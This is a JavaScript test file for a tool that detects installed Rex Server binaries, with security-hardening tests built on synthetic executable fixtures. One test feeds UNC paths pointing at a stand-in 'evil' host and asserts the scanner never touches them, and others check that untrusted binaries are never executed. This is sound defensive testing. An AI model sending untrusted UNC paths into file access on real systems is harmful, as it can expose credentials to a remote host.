  const customHome = '/home/custom-rex-user';
  const customHomeRex = `${customHome}/.local/bin/rex`;
  const customHomeFs = makeVirtualFs([customHomeRex], {
    contents: { [customHomeRex]: Buffer.from('\x7fELF\x02\x01\x01\x00superlogical\0api: revision\0') },
  });
  const envHomeVerify = await verifyInstalledTarget(rexUtilEntry, {
    platform: 'linux',
    isWin: false,
    env: { HOME: customHome, PATH: `${customHome}/.local/bin` },
    fs: customHomeFs,
    readElfArch: () => 'x64',
    probeVersion: false,
  });
  assert.equal(envHomeVerify.verified, true, 'verifyInstalledTarget must honor env.HOME when homeDir is omitted');
  assert.equal(envHomeVerify.binaryPath, customHomeRex);

  const envHomeUninstall = await planPackageUninstall(rexUtilEntry, {
    platform: 'linux',
    env: { HOME: customHome, PATH: `${customHome}/.local/bin` },
    fs: customHomeFs,
    noExec: true,
    classify: () => 'manual',
  });
  assert.equal(envHomeUninstall.status, 'manual');
  assert.equal(envHomeUninstall._activePath, customHomeRex, 'planPackageUninstall must honor env.HOME when homeDir is omitted');
});

test('#1018 round3 high-effort codex hardening: untrusted ProgramFiles detect-only, symlinked Linux GUI rejection, strict PATHEXT, WinGet Links remediation dir, and FAT_MAGIC_64', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');

  // 1. User-writable env-supplied `ProgramFiles` stays detect-only (never executes `rex.exe version`)
  const customPf = 'C:\\Users\\dev\\WritablePF';
  const customPfServer = `${customPf}\\Rex Server\\rex.exe`;
  let customPfSpawns = 0;
  const customPfProbe = probeSuperlogicalRexBinary(customPfServer, {
    platform: 'win32',
    programFiles: customPf,
    localAppData: LAD,
    anchored: true,
    fs: makeVirtualFs([customPfServer]),
    spawnSync: () => {
      customPfSpawns++;
      return { status: 0, stdout: 'rex 1.0.4\napi: revision 15\n', stderr: '' };
    },
  });
  assert.equal(customPfSpawns, 0, 'env-supplied non-OS ProgramFiles must remain detect-only (never executed)');
  assert.equal(customPfProbe.isSuperlogicalRex, true);
  assert.equal(customPfProbe.version, null);

  // 2. Symlink `/usr/local/bin/rex` -> legacy Linux GUI `/opt/Superlogical/Rex/rex` (even with Superlogical marker) is rejected
  const guiSymlinkFs = makeVirtualFs(['/usr/local/bin/rex', '/opt/Superlogical/Rex/rex'], {
    realpaths: {
      '/usr/local/bin/rex': '/opt/Superlogical/Rex/rex',
      '/opt/Superlogical/Rex/rex': '/opt/Superlogical/Rex/rex',
    },
    contents: {
      '/opt/Superlogical/Rex/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical.com/rex\0api: revision\0'),
    },
  });
  const guiSymlinkVerify = await verifyInstalledTarget(rexUtilEntry, {
    platform: 'linux',
    isWin: false,
    homeDir: '/home/dev',
    env: { HOME: '/home/dev', PATH: '/usr/local/bin' },
    fs: guiSymlinkFs,
    probeVersion: false,
  });
  assert.equal(guiSymlinkVerify.verified, false, 'symlinked legacy Linux GUI /opt/Superlogical/Rex/rex must never verify as Rex Server');

  // 3. Explicit `PATHEXT=.CMD` (omitting `.EXE`) prevents reporting x64 rex.exe as shadowing native ARM64 rex.exe
  const bundledX64 = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const msiArm64 = `${PF}\\Rex Server\\rex.exe`;
  const pathextNoExe = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    env: { PathExt: '.CMD' },
    hostArch: 'arm64',
    fs: makeVirtualFs([bundledX64, msiArm64]),
    readPeArch: (p) => (p === msiArm64 ? 'arm64' : 'x64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [bundledX64]: '1.0.2', [msiArm64]: '1.0.3' }),
  });
  assert.equal(pathextNoExe.installed[0].companions[0].path, msiArm64, 'PATHEXT=.CMD must not treat x64 rex.exe as active PATH shadow');
  assert.equal(pathextNoExe.installed[0].companions[0].archMismatch, false);

  // 4. WinGet Links PATH entry is named in shadowing remediation instead of the un-PATHed package folder
  const wingetDir = `${LAD}\\Microsoft\\WinGet\\Packages\\Superlogical.RexServer_abc`;
  const wingetArm64 = `${wingetDir}\\rex.exe`;
  const wingetLinksDir = `${LAD}\\Microsoft\\WinGet\\Links`;
  const wingetLinkShim = `${wingetLinksDir}\\rex.exe`;
  const wingetShadow = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${wingetLinksDir}`,
    hostArch: 'arm64',
    fs: makeVirtualFs([bundledX64, wingetArm64, wingetLinkShim], {
      dirs: { [`${LAD}\\Microsoft\\WinGet\\Packages`]: ['Superlogical.RexServer_abc'] },
      realpaths: { [wingetLinkShim]: wingetArm64, [wingetArm64]: wingetArm64, [bundledX64]: bundledX64 },
    }),
    readPeArch: (p) => (p === wingetArm64 ? 'arm64' : 'x64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [bundledX64]: '1.0.2', [wingetArm64]: '1.0.3' }),
  });
  assert.equal(wingetShadow.installed[0].companions[0].path, bundledX64);
  assert.equal(wingetShadow.installed[0].companions[0].archMismatch, true);
  assert.ok(
    wingetShadow.installed[0].companions[0].remediation?.includes(wingetLinksDir),
    `remediation should reference actual PATH entry ${wingetLinksDir}, got: ${wingetShadow.installed[0].companions[0].remediation}`
  );

  // 5. 64-bit Universal/Fat Mach-O headers (FAT_MAGIC_64 / FAT_CIGAM_64) are recognized for macOS Rex helpers
  const macApp = '/Applications/Rex.app';
  const macHelper = `${macApp}/Contents/Helpers/rex`;
  for (const magicBytes of [
    Buffer.from([0xca, 0xfe, 0xba, 0xbf, 0x00, 0x00, 0x00, 0x02]),
    Buffer.from([0xbf, 0xba, 0xfe, 0xca, 0x02, 0x00, 0x00, 0x00]),
  ]) {
    const fat64Res = probeSuperlogicalRexBinary(macHelper, {
      platform: 'darwin',
      anchored: true,
      bundleRoot: macApp,
      fs: makeVirtualFs([macHelper, macApp], { contents: { [macHelper]: magicBytes } }),
    });
    assert.equal(fat64Res.isSuperlogicalRex, true, 'FAT_MAGIC_64 / FAT_CIGAM_64 macOS helper must be recognized');
  }
});

function buildSyntheticPeWithVersion({ productVersion = null, fileVersion = null } = {}) {
  const align4 = (n) => (n + 3) & ~3;
  const makeBlock = (key, valueBuf, type, children = []) => {
    const keyBuf = Buffer.from(`${key}\0`, 'utf16le');
    const headerLen = align4(6 + keyBuf.length);
    const valLenBytes = valueBuf ? valueBuf.length : 0;
    const valLenField = type === 1 && valueBuf ? Math.floor(valueBuf.length / 2) : valLenBytes;
    const valEnd = align4(headerLen + valLenBytes);
    const childParts = [];
    for (const ch of children) {
      childParts.push(ch);
      const pad = align4(ch.length) - ch.length;
      if (pad > 0) childParts.push(Buffer.alloc(pad));
    }
    const childrenBuf = Buffer.concat(childParts);
    const totalLen = valEnd + childrenBuf.length;
    const out = Buffer.alloc(totalLen);
    out.writeUInt16LE(totalLen, 0);
    out.writeUInt16LE(valLenField, 2);
    out.writeUInt16LE(type, 4);
    keyBuf.copy(out, 6);
    if (valueBuf) valueBuf.copy(out, headerLen);
    childrenBuf.copy(out, valEnd);
    return out;
  };

  const strNodes = [];
  if (productVersion) strNodes.push(makeBlock('ProductVersion', Buffer.from(`${productVersion}\0`, 'utf16le'), 1));
  if (fileVersion) strNodes.push(makeBlock('FileVersion', Buffer.from(`${fileVersion}\0`, 'utf16le'), 1));
  const strTable = makeBlock('040904b0', null, 1, strNodes);
  const strFileInfo = makeBlock('StringFileInfo', null, 1, [strTable]);
  const ffi = Buffer.alloc(52);
  ffi.writeUInt32LE(0xfeef04bd, 0);
  const verResource = makeBlock('VS_VERSION_INFO', ffi, 0, [strFileInfo]);

  // Build minimal PE32+ image with single `.rsrc` section at RVA 0x2000, raw offset 0x200
  const rsrcRva = 0x2000;
  const rsrcRaw = 0x200;
  // 3 resource directories (each 24 bytes: 16B hdr + 8B entry) + 16B data entry = 88 bytes -> align to 0x60
  const dir1Off = 0;
  const dir2Off = 24;
  const dir3Off = 48;
  const dataEntryOff = 72;
  const verDataOff = 96;
  const rsrcBuf = Buffer.alloc(verDataOff + verResource.length);
  // Level 1: RT_VERSION (16) -> subdir dir2Off
  rsrcBuf.writeUInt16LE(1, dir1Off + 14);
  rsrcBuf.writeUInt32LE(16, dir1Off + 16);
  rsrcBuf.writeUInt32LE((0x80000000 | dir2Off) >>> 0, dir1Off + 20);
  // Level 2: ID 1 -> subdir dir3Off
  rsrcBuf.writeUInt16LE(1, dir2Off + 14);
  rsrcBuf.writeUInt32LE(1, dir2Off + 16);
  rsrcBuf.writeUInt32LE((0x80000000 | dir3Off) >>> 0, dir2Off + 20);
  // Level 3: Lang 0x0409 -> dataEntryOff
  rsrcBuf.writeUInt16LE(1, dir3Off + 14);
  rsrcBuf.writeUInt32LE(0x0409, dir3Off + 16);
  rsrcBuf.writeUInt32LE(dataEntryOff, dir3Off + 20);
  // Data entry
  rsrcBuf.writeUInt32LE(rsrcRva + verDataOff, dataEntryOff);
  rsrcBuf.writeUInt32LE(verResource.length, dataEntryOff + 4);
  verResource.copy(rsrcBuf, verDataOff);

  const peBuf = Buffer.alloc(rsrcRaw + rsrcBuf.length);
  // DOS header
  peBuf[0] = 0x4d;
  peBuf[1] = 0x5a;
  const peOffset = 0x80;
  peBuf.writeUInt32LE(peOffset, 0x3c);
  // PE signature + COFF header
  peBuf.write('PE\0\0', peOffset, 'latin1');
  peBuf.writeUInt16LE(0xaa64, peOffset + 4); // ARM64
  peBuf.writeUInt16LE(1, peOffset + 6); // NumberOfSections
  const optSize = 0xf0;
  peBuf.writeUInt16LE(optSize, peOffset + 20);
  // Optional header PE32+
  const optOffset = peOffset + 24;
  peBuf.writeUInt16LE(0x020b, optOffset);
  peBuf.writeUInt32LE(16, optOffset + 108); // NumberOfRvaAndSizes
  // DataDirectory[2] = Resource Directory
  peBuf.writeUInt32LE(rsrcRva, optOffset + 112 + 16);
  peBuf.writeUInt32LE(rsrcBuf.length, optOffset + 112 + 20);
  // Section header `.rsrc`
  const secOffset = optOffset + optSize;
  peBuf.write('.rsrc\0\0\0', secOffset, 'latin1');
  peBuf.writeUInt32LE(rsrcBuf.length, secOffset + 8);
  peBuf.writeUInt32LE(rsrcRva, secOffset + 12);
  peBuf.writeUInt32LE(rsrcBuf.length, secOffset + 16);
  peBuf.writeUInt32LE(rsrcRaw, secOffset + 20);
  rsrcBuf.copy(peBuf, rsrcRaw);
  return peBuf;
}

test('#1446 desktop scan reads PE metadata when PowerShell times out and prefers live versions on success', async () => {
  const exe = 'C:\\Apps\\Example.exe';
  const pe = buildSyntheticPeWithVersion({ productVersion: '1.2.3', fileVersion: '1.2.0.0' });
  const opts = {
    platform: 'win32', hostArch: 'arm64', cliCompanions: false,
    catalog: [{ id: 'example', name: 'Example', exePaths: [exe] }],
    fs: makeVirtualFs([exe], { contents: { [exe]: pe } }),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH }),
    resolveWindowsRegExe: () => assert.fail('no MSIX candidates'),
  };
  const timedOut = await scanDesktopApps({ ...opts, execCapture: () => ({ code: -1, timedOut: true }) });
  assert.equal(timedOut.installed[0].version, '1.2.3');
  const success = await scanDesktopApps({ ...opts, execCapture: makeWinProbe({ [exe]: '2.0.0' }) });
  assert.equal(success.installed[0].version, '2.0.0');
});

test('#1018 copilot review fixes: UNC root rejection, legacy rex-server identity, POSIX rex process tracking, utility status/doctor parity, TUI Doctor merge, system ELF version probe, and PE version metadata', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');
  const reg = { utilities: [rexUtilEntry] };

  // 1. UNC ProgramFiles / LOCALAPPDATA must NEVER reach fs.existsSync / fs.readdirSync / fs.statSync
  const touchedUncPaths = [];
  const uncGuardFs = {
    constants: fs.constants,
    existsSync: (p) => { if (/^(?:\\\\|\/\/)/i.test(String(p))) touchedUncPaths.push(`exists:${p}`); return false; },
    statSync: (p) => { if (/^(?:\\\\|\/\/)/i.test(String(p))) touchedUncPaths.push(`stat:${p}`); throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' }); },
    readdirSync: (p) => { if (/^(?:\\\\|\/\/)/i.test(String(p))) touchedUncPaths.push(`readdir:${p}`); return []; },
    readFileSync: (p) => { if (/^(?:\\\\|\/\/)/i.test(String(p))) touchedUncPaths.push(`readFile:${p}`); throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' }); },
    realpathSync: (p) => { if (/^(?:\\\\|\/\/)/i.test(String(p))) touchedUncPaths.push(`realpath:${p}`); throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' }); },
  };
  assert.deepEqual(resolveRexWindowsClientPaths({ programFiles: '\\\\evil\\pf', localAppData: '\\\\evil\\lad' }), []);
  assert.deepEqual(resolveRexWindowsWingetServerPaths({ programFiles: '\\\\evil\\pf', localAppData: '\\\\evil\\lad', fs: uncGuardFs }), []);
  const uncDesktopRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: '\\\\evil\\pf',
    localAppData: '\\\\evil\\lad',
    pathEnv: '\\\\evil\\pf\\Rex Server',
    noExec: true,
    fs: uncGuardFs,
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({}),
  });
  assert.equal(uncDesktopRes.installed.length, 0);
  assert.equal(readPeVersion('\\\\evil\\share\\rex.exe', { fs: uncGuardFs }), null);
  assert.deepEqual(touchedUncPaths, [], `UNC roots/candidates must never touch filesystem: ${JSON.stringify(touchedUncPaths)}`);

  // 2. Legacy ~/.local/bin/rex-server symlinked to Perl /usr/bin/rex is rejected without executing it
  const perlLink = '/home/dev/.local/bin/rex-server';
  let legacySpawned = 0;
  const legacyPerlUtil = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/home/dev/.local/bin:/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs([perlLink, '/usr/bin/rex'], {
      realpaths: { [perlLink]: '/usr/bin/rex', '/usr/bin/rex': '/usr/bin/rex' },
      contents: { '/usr/bin/rex': '#!/usr/bin/perl\nuse Rex::CLI;\n' },
    }),
    spawnSync: () => { legacySpawned++; return { status: 0, stdout: 'rex 1.0.0\napi: revision 1\n', stderr: '' }; },
  });
  assert.equal(legacyPerlUtil.length, 0, 'legacy rex-server symlinked to Perl /usr/bin/rex must be rejected');
  assert.equal(legacySpawned, 0, 'rejected legacy Perl symlink must never execute');

  // Non-Perl arbitrary ELF at ~/.local/bin/rex-server without Superlogical marker is also rejected
  const unrelatedLegacy = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/home/dev/.local/bin',
    hostArch: 'x64',
    fs: makeVirtualFs([perlLink], {
      contents: { [perlLink]: Buffer.from('\x7fELF\x02\x01\x01\x00unrelated-binary-payload') },
    }),
  });
  assert.equal(unrelatedLegacy.length, 0, 'unrelated ELF named rex-server without Superlogical marker must be rejected');

  // 3. POSIX unified `rex` companion process tracking counts verified Superlogical `rex` and rejects Perl Rex
  const verifiedRexApp = {
    ...REX,
    installed: true,
    headless: true,
    installPath: '/usr/local/bin/rex',
    companions: [{ id: 'rex-server', name: 'rex', installed: true, path: '/usr/local/bin/rex', version: '1.0.2', arch: 'x64' }],
  };
  const procReg = buildDynamicProcessRegistry([{ id: 'none', commands: [] }], [verifiedRexApp], { platform: 'linux' });
  assert.ok(procReg.desktopNames.get('superlogical-rex')?.includes('rex'), 'verified POSIX rex companion must register for tracking');
  assert.ok(procReg.anchoredNames.has('rex'), 'registered POSIX rex companion must be path-anchored');
  assert.equal(isCompanionProcessPathAnchored('rex', '/usr/local/bin/rex', { platform: 'linux', verifiedPaths: ['/usr/local/bin/rex'], fs: makeVirtualFs([]) }), true);
  assert.equal(isCompanionProcessPathAnchored('rex', '/usr/bin/rex', { platform: 'linux', verifiedPaths: ['/usr/local/bin/rex'], fs: makeVirtualFs([]) }), false);
  assert.equal(isCompanionProcessPathAnchored('rex', '/usr/bin/perl', { platform: 'linux', verifiedPaths: ['/usr/local/bin/rex'], fs: makeVirtualFs([]) }), false);

  const MB = 1024 * 1024;
  const procSnap = await scanRunningProcesses({
    harnesses: [{ id: 'none', commands: [] }],
    desktopApps: [verifiedRexApp],
    platform: 'linux',
    home: '/home/dev',
    fs: makeVirtualFs(['/usr/local/bin/rex']),
    rawProcesses: [
      { name: 'rex', lower: 'rex', pid: 501, ramBytes: 64 * MB, exePath: '/usr/local/bin/rex' },
      { name: 'rex', lower: 'rex', pid: 502, ramBytes: 99 * MB, exePath: '/usr/bin/rex' },
      { name: 'rex', lower: 'rex', pid: 503, ramBytes: 88 * MB, exePath: '/usr/bin/perl' },
      { name: 'rex', lower: 'rex', pid: 504, ramBytes: 77 * MB, exePath: null },
    ],
  });
  assert.deepEqual(procSnap.byDesktop.get('superlogical-rex'), { running: true, pidCount: 1, ramBytes: 64 * MB });
  assert.deepEqual(procSnap.activeProcesses, [{ name: 'rex', pidCount: 1, ramBytes: 64 * MB, pids: [501] }]);

  // 4. Status utility arch warnings emit beyond the 6-item cap under --no-desktop, include remediation/docs, and deduplicate companions
  const sharedRexExe = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const mismatchedRexUtil = {
    id: 'util-rex-server',
    name: 'Superlogical Rex Server',
    installed: true,
    activePath: sharedRexExe,
    version: '1.0.2',
    arch: 'x64',
    hostArch: 'arm64',
    archStatus: 'emulated',
    archMismatch: true,
    archNote: `Rex server/CLI (rex.exe) is running under x64 emulation on ARM64. Install native ARM64 Rex Server MSI: ${REX_WIN_WINGET_REMEDIATION} (docs: ${REX_DOCS_URL})`,
    remediation: REX_WIN_WINGET_REMEDIATION,
    remediationSteps: [REX_WIN_WINGET_SOURCE_CMD, REX_WIN_WINGET_INSTALL_CMD],
    docsUrl: REX_DOCS_URL,
  };
  const manyUtils = [
    ...Array.from({ length: 7 }, (_, i) => ({ id: `util-a-${i}`, name: `Alpha ${i}`, installed: true, archMismatch: false })),
    mismatchedRexUtil,
  ];
  const printedNoDesktop = [];
  const origLog = console.log;
  console.log = (...args) => printedNoDesktop.push(args.join(' '));
  try {
    printUtilityArchWarnings(manyUtils, null, 120, { c, cleanSingleLine, wrapSegments, wrapIndentedText }, false);
  } finally {
    console.log = origLog;
  }
  const utilStatusOut = stripAnsi(printedNoDesktop.join('\n')).replace(/\s+/g, ' ');
  assert.ok(utilStatusOut.includes('Superlogical Rex Server: x64 on arm64'), utilStatusOut);
  assert.ok(utilStatusOut.includes(REX_WIN_WINGET_INSTALL_CMD), utilStatusOut);
  assert.ok(utilStatusOut.includes(REX_DOCS_URL), utilStatusOut);

  // Deduplicated when same binary is already reported as a desktop companion
  const nativeClientEmulatedCompDesktop = {
    installed: [{
      id: 'superlogical-rex',
      name: 'Superlogical Rex',
      installed: true,
      installPath: `${PF}\\Superlogical\\Rex\\rexapp.exe`,
      arch: 'arm64',
      hostArch: 'arm64',
      archStatus: 'native',
      archMismatch: false,
      companions: [{
        id: 'rex-server',
        name: 'rex.exe',
        installed: true,
        path: sharedRexExe,
        arch: 'x64',
        hostArch: 'arm64',
        archStatus: 'emulated',
        archMismatch: true,
        archNote: mismatchedRexUtil.archNote,
        remediation: REX_WIN_WINGET_REMEDIATION,
        remediationSteps: [REX_WIN_WINGET_SOURCE_CMD, REX_WIN_WINGET_INSTALL_CMD],
        docsUrl: REX_DOCS_URL,
      }],
    }],
  };
  const printedDedup = [];
  console.log = (...args) => printedDedup.push(args.join(' '));
  try {
    printUtilityArchWarnings(manyUtils, nativeClientEmulatedCompDesktop, 120, { c, cleanSingleLine, wrapSegments, wrapIndentedText }, false);
  } finally {
    console.log = origLog;
  }
  assert.equal(printedDedup.length, 0, 'utility arch warning must deduplicate binary already reported as desktop companion');

  // 5. Doctor emits utility arch finding when detectDesktopApps=false and deduplicates when desktop companion is present
  const docNoDesktop = runDoctorDiagnostics({
    harnesses: [],
    artifacts: [],
    ecosystem: { mcpServers: [], lsps: [], skills: [], hooks: [], rules: [], statuslines: [] },
    desktopInfo: null,
    detectDesktopApps: false,
    utilities: [mismatchedRexUtil],
    configFiles: [],
    pathEnv: '',
    platform: 'win32',
  });
  const utilDocFinding = docNoDesktop.items.find((it) => it.key === 'arch-utility:util-rex-server');
  assert.ok(utilDocFinding, 'Doctor must emit arch-utility:util-rex-server even when detectDesktopApps=false');
  assert.equal(utilDocFinding.severity, 'warn');
  assert.equal(resolveDesktopArchItemDisplay(utilDocFinding).pathLabel, 'Binary: ');
  const utilSteps = buildArchRemediationSteps(utilDocFinding, 'Superlogical Rex Server', sharedRexExe, { platform: 'win32' });
  assert.ok(utilSteps.some((s) => s.includes(REX_WIN_WINGET_INSTALL_CMD)), utilSteps.join('\n'));
  assert.ok(utilSteps.some((s) => s.includes(REX_DOCS_URL)), utilSteps.join('\n'));

  const docWithDesktop = runDoctorDiagnostics({
    harnesses: [],
    artifacts: [],
    ecosystem: { mcpServers: [], lsps: [], skills: [], hooks: [], rules: [], statuslines: [] },
    desktopInfo: nativeClientEmulatedCompDesktop,
    detectDesktopApps: true,
    utilities: [mismatchedRexUtil],
    configFiles: [],
    pathEnv: '',
    platform: 'win32',
  });
  assert.equal(docWithDesktop.items.filter((it) => it.kind === 'arch').length, 1, 'Doctor must deduplicate utility arch finding when same binary is reported as companion');
  assert.equal(docWithDesktop.items.find((it) => it.kind === 'arch')?.key, 'arch-companion:superlogical-rex:rex-server');

  // 6. TUI Doctor `computeInMemoryDoctorDiagnostics` + `mergeDoctorDiagnostics` preserves companion & utility arch findings
  const inMemWithDesktop = computeInMemoryDoctorDiagnostics({
    harnesses: [],
    artifacts: [],
    desktopInfo: nativeClientEmulatedCompDesktop,
    detectDesktopApps: true,
    utilities: [mismatchedRexUtil],
    platform: 'win32',
  });
  const mergedWithDesktop = mergeDoctorDiagnostics(inMemWithDesktop, docWithDesktop);
  assert.equal(
    mergedWithDesktop.items.filter((it) => it.key === 'arch-companion:superlogical-rex:rex-server').length,
    1,
    'mergeDoctorDiagnostics must retain companion arch warning for native ARM64 client + x64 server'
  );
  assert.equal(mergedWithDesktop.items.filter((it) => it.kind === 'arch').length, 1, 'merged Doctor must not duplicate companion and utility arch findings');

  const inMemNoDesktop = computeInMemoryDoctorDiagnostics({
    harnesses: [],
    artifacts: [],
    desktopInfo: null,
    detectDesktopApps: false,
    utilities: [mismatchedRexUtil],
    platform: 'win32',
  });
  const mergedNoDesktop = mergeDoctorDiagnostics(inMemNoDesktop, docNoDesktop);
  assert.ok(
    mergedNoDesktop.items.some((it) => it.key === 'arch-utility:util-rex-server'),
    'mergeDoctorDiagnostics must retain utility arch finding when detectDesktopApps=false'
  );

  // 7. Root-owned non-writable Superlogical ELF at /usr/local/bin/rex or Fedora /usr/bin/rex (no dpkg) probes `rex version`
  const fedoraCalls = [];
  const fedoraFs = makeVirtualFs(['/usr/local/bin/rex'], {
    dirs: { '/': [], '/usr': [], '/usr/local': [], '/usr/local/bin': [] },
    modes: { '/': 0o040755, '/usr': 0o040755, '/usr/local': 0o040755, '/usr/local/bin': 0o040755, '/usr/local/bin/rex': 0o100755 },
    uids: { '/': 0, '/usr': 0, '/usr/local': 0, '/usr/local/bin': 0, '/usr/local/bin/rex': 0 },
    contents: { '/usr/local/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical.com/rex\0api: revision\0') },
  });
  const fedoraProbe = probeSuperlogicalRexBinary('/usr/local/bin/rex', {
    platform: 'linux',
    fs: fedoraFs,
    spawnSync: (cmd, args) => {
      fedoraCalls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.5\napi: revision 15\n', stderr: '' };
    },
  });
  assert.equal(fedoraProbe.isSuperlogicalRex, true);
  assert.equal(fedoraProbe.version, '1.0.5', 'root-owned non-writable marker-confirmed /usr/local/bin/rex must probe version');
  assert.deepEqual(fedoraCalls, [{ cmd: '/usr/local/bin/rex', args: ['version'] }]);
  // And under noExec it still detects statically without executing
  const fedoraNoExec = probeSuperlogicalRexBinary('/usr/local/bin/rex', { platform: 'linux', fs: fedoraFs, noExec: true });
  assert.equal(fedoraNoExec.isSuperlogicalRex, true);
  assert.equal(fedoraNoExec.version, null);
  // While non-root /usr/local/bin/rex stays detect-only (never executed)
  let nonRootUsrLocalSpawned = 0;
  const nonRootUsrLocal = probeSuperlogicalRexBinary('/usr/local/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/usr/local/bin/rex'], {
      uids: { '/usr/local/bin/rex': 1000 },
      contents: { '/usr/local/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical.com/rex\0api: revision\0') },
    }),
    spawnSync: () => { nonRootUsrLocalSpawned++; return { status: 0, stdout: 'rex 1.0.5\napi: revision 15\n', stderr: '' }; },
  });
  assert.equal(nonRootUsrLocalSpawned, 0, 'user-owned /usr/local/bin/rex must stay detect-only');
  assert.equal(nonRootUsrLocal.isSuperlogicalRex, true);
  assert.equal(nonRootUsrLocal.version, null);

  // 8. Windows utility scans (sync & async) read PE ProductVersion/FileVersion without executing %LOCALAPPDATA% / user WinGet binaries
  const peProductBuf = buildSyntheticPeWithVersion({ productVersion: '1.0.4-preview.1', fileVersion: '1.0.4.0' });
  const peFileOnlyBuf = buildSyntheticPeWithVersion({ fileVersion: '1.0.3.2' });
  assert.equal(parsePeVersionBuffer(peProductBuf), '1.0.4-preview.1');
  assert.equal(parsePeVersionBuffer(peFileOnlyBuf), '1.0.3.2');

  const userWinGetExe = `${LAD}\\Microsoft\\WinGet\\Packages\\Superlogical.RexServer_abc\\rex.exe`;
  let peUtilSpawned = 0;
  const userPeFs = makeVirtualFs([userWinGetExe], {
    dirs: { [`${LAD}\\Microsoft\\WinGet\\Packages`]: ['Superlogical.RexServer_abc'] },
    contents: { [userWinGetExe]: peProductBuf },
  });
  const syncPeRows = scanInstalledUtilities({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    homeDir: 'C:\\Users\\dev',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Microsoft\\WinGet\\Packages\\Superlogical.RexServer_abc`,
    hostArch: 'arm64',
    fs: userPeFs,
    readPeArch: () => 'arm64',
    spawnSync: () => { peUtilSpawned++; return { status: 0, stdout: 'rex 9.9.9\napi: revision 99\n', stderr: '' }; },
  });
  assert.equal(syncPeRows.length, 1);
  assert.equal(syncPeRows[0].version, '1.0.4-preview.1', 'sync Windows utility scan must read PE ProductVersion without executing user-scope WinGet binary');

  const asyncPeRows = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    homeDir: 'C:\\Users\\dev',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Microsoft\\WinGet\\Packages\\Superlogical.RexServer_abc`,
    hostArch: 'arm64',
    fs: userPeFs,
    readPeArch: () => 'arm64',
    spawnSync: () => { peUtilSpawned++; return { status: 0, stdout: 'rex 9.9.9\napi: revision 99\n', stderr: '' }; },
  });
  assert.equal(asyncPeRows.length, 1);
  assert.equal(asyncPeRows[0].version, '1.0.4-preview.1', 'async Windows utility scan must read PE ProductVersion without executing user-scope WinGet binary');
  assert.equal(peUtilSpawned, 0, 'PE version metadata read must never spawn user-scope WinGet rex.exe');
});
